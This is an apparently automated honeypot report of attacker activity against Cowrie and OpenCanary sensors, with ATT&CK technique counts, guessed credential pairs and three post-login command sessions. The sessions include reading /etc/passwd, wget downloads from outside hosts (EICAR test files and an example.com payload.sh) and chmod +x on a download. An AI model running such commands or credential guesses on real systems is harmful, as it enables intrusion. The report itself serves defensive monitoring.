# Observed Adversary Patterns: Credentials, Commands & MITRE ATT&CK Breakdown
**Generated:** 2026-11-24 10:32 UTC

## 1. Service & Protocol Exposure Breakdown
- **Cowrie (TELNET)**: 2 connection/interaction events
- **Cowrie (SSH)**: 1 connection/interaction events
- **OpenCanary (HTTP)**: 1 connection/interaction events
- **OpenCanary (FTP)**: 1 connection/interaction events

## 2. MITRE ATT&CK Technique Distribution
- **T1059.004 - Command and Scripting Interpreter: Unix Shell**: 7 events (30.4%)
- **T1110.001 - Brute Force: Password Guessing**: 5 events (21.7%)
- **T1105 - Ingress Tool Transfer**: 5 events (21.7%)
- **T1082 - System Information Discovery**: 2 events (8.7%)
- **T1033 - System Owner/User Discovery**: 2 events (8.7%)
- **T1087.001 - Account Discovery: Local Account**: 2 events (8.7%)

## 3. Top Targeted Usernames & Credential Pairs
### Top Usernames
- `admin` (3 attempts)
- `root` (1 attempts)
- `ftpadmin` (1 attempts)

### Top Credential Pairs (`username:password`)
- `admin:ChangeMe123` (2 attempts)
- `root:AdminPass@123` (1 attempts)
- `admin:Password123` (1 attempts)
- `ftpadmin:Winter2026!` (1 attempts)

## 4. Post-Login Session Command Sequences
### Session `d69e7271c181`
1. `uname -a`
2. `id`
3. `cat /etc/passwd`
4. `wget http://172.18.0.1:8888/eicar.com`
5. `chmod +x eicar.com`
6. `exit`
### Session `40dc9368d20b`
1. `elnet 127.0.0.1 23`
2. `wget https://secure.eicar.org/eicar.com`
3. `exitexit`
4. `exit`
### Session `ef7b64ac0d19`
1. `uname -a`
2. `whoami`
3. `cat /etc/passwd`
4. `wget http://example.com/payload.sh`
5. `exitexit`
6. `exit`
